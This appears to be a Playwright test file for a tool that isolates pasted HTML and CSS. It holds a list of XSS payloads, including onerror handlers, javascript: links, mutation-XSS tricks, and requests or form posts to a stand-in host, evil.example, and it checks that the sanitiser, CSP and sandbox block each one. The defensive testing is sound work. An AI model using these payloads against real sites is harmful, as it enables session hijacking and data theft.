import { expect, test } from "@playwright/test";
import { contentSecurityPolicy } from "../../src/lib/analysis/sandbox-document";
import { analyse, watchForEscapes } from "./helpers";

/**
 * Malicious inputs. Each one tries to run script, reach the parent page,
 * navigate, open dialogs or load something from outside. None may succeed,
 * and the analysis must still finish.
 */
const PAYLOADS: { name: string; html: string; css?: string; mode?: "fragment" | "page" }[] = [
  { name: "script element", html: `<script>parent.__pwned = 1; alert(1)</script><p>x</p>` },
  { name: "img onerror", html: `<img src="x" onerror="alert(1); parent.__pwned = 1">` },
  { name: "svg onload and svg script", html: `<svg onload="alert(1)"><script>alert(2)</script></svg>` },
  { name: "body onload in a page", mode: "page", html: `<!DOCTYPE html><html><body onload="alert(1)"><p>x</p></body></html>` },
  { name: "autofocus onfocus", html: `<input autofocus onfocus="alert(1)">` },
  { name: "javascript: link and form", html: `<a href="javascript:alert(1)" id="a">x</a><form action="javascript:alert(2)"><button>Go</button></form>` },
  { name: "meta refresh to another site", mode: "page", html: `<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0;url=https://evil.example/"></head><body><p>x</p></body></html>` },
  { name: "base href + relative image", mode: "page", html: `<!DOCTYPE html><html><head><base href="https://evil.example/"></head><body><img src="pixel.png" alt="p"></body></html>` },
  { name: "external image, srcset and picture", html: `<img src="https://evil.example/a.png" alt="a"><img srcset="https://evil.example/b.png 2x" alt="b"><picture><source srcset="https://evil.example/c.webp"><img src="https://evil.example/c.png" alt="c"></picture>` },
  { name: "external stylesheet and preload", html: `<link rel="stylesheet" href="https://evil.example/x.css"><link rel="preload" as="font" href="https://evil.example/f.woff2"><p>x</p>` },
  { name: "CSS import, background and font-face", html: `<p class="x">x</p>`, css: `@import url("https://evil.example/i.css"); .x { background: url(https://evil.example/bg.png); } @font-face { font-family: E; src: url(https://evil.example/e.woff2); } .x { font-family: E; }` },
  { name: "style attribute URL", html: `<div style="background-image: url('https://evil.example/s.png'); width: 10px; height: 10px"></div>` },
  { name: "nested iframe with src and srcdoc", html: `<iframe src="https://evil.example/"></iframe><iframe srcdoc="<script>parent.parent.__pwned=1</script>"></iframe>` },
  { name: "object and embed", html: `<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/y.swf">` },
  { name: "closing style from the CSS field", html: `<p>x</p>`, css: `p{}</style><script>alert(1)</script><img src=x onerror=alert(2)>` },
  { name: "noscript mutation XSS", html: `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>` },
  { name: "math/svg namespace confusion", html: `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>` },
  { name: "cookie and storage access", html: `<img src=x onerror="document.cookie='pwned=1'; localStorage.setItem('pwned','1')">` },
  { name: "window.open and top navigation", html: `<img src=x onerror="window.open('https://evil.example'); top.location='https://evil.example'">` },
  { name: "svg animate setting a javascript: href", html: `<svg><a><animate attributeName="href" values="javascript:alert(1)"/><text y="20">x</text></a></svg>` },
  { name: "form submission", html: `<form action="https://evil.example/collect" method="post"><input name="a" value="1"><button>Send</button></form>` },
];

test.describe("isolation of pasted code", () => {
  test.beforeEach(async ({ page }) => {
    await page.goto("/");
  });

  for (const payload of PAYLOADS) {
    test(payload.name, async ({ page }) => {
      const watch = await watchForEscapes(page);
      await analyse(page, { html: payload.html, css: payload.css, mode: payload.mode ?? "fragment" });
      await expect(page.getByTestId("status")).toContainText("Done.");
      await watch.assertNothingEscaped();
      const storage = await page.evaluate(() => localStorage.getItem("pwned"));
      expect(storage).toBeNull();
    });
  }

  test("reports external resources that were not loaded", async ({ page }) => {
    await analyse(page, {
      html: `<img src="https://images.example/cat.png" alt="Cat">`,
      css: `@font-face { font-family: X; src: url(https://fonts.example/x.woff2); }`,
      mode: "fragment",
    });
    const external = page.getByTestId("external");
    await expect(external).toContainText("https://images.example/cat.png");
    await expect(external).toContainText("https://fonts.example/x.woff2");
  });

  test("lists what was removed before analysis", async ({ page }) => {
    await analyse(page, { html: `<script>1</script><button onclick="x()">Go</button>`, mode: "fragment" });
    const removed = page.getByTestId("removed");
    await expect(removed.locator('[data-removed-kind="script"]')).toContainText(": 1");
    await expect(removed.locator('[data-removed-kind="event-handler"]')).toContainText(": 1");
  });
});

/**
 * Second barrier on its own: even if the sanitiser missed something, the CSP
 * plus the sandbox must stop it. This renders raw, unsanitised markup in an
 * iframe set up exactly like the real one.
 */
test("the CSP and sandbox stop unsanitised markup by themselves", async ({ page }) => {
  await page.goto("/");
  const watch = await watchForEscapes(page);
  const csp = contentSecurityPolicy("testnonce");
  await page.evaluate((policy) => {
    const raw = `<!DOCTYPE html><html><head>
      <meta http-equiv="Content-Security-Policy" content="${policy}">
      </head><body>
      <script>parent.__pwned = 1; alert(1)</script>
      <img src="https://evil.example/a.png" onerror="alert(2)">
      <img src="x" onerror="alert(3)">
      <link rel="stylesheet" href="https://evil.example/x.css">
      <iframe src="https://evil.example/"></iframe>
      <a id="l" href="javascript:alert(4)">x</a>
      <script nonce="wrong">alert(5)</script>
      </body></html>`;
    const iframe = document.createElement("iframe");
    iframe.setAttribute("sandbox", "allow-scripts");
    iframe.srcdoc = raw;
    document.body.appendChild(iframe);
    return new Promise((resolve) => iframe.addEventListener("load", resolve));
  }, csp);
  await page.waitForTimeout(500);
  await watch.assertNothingEscaped();
});
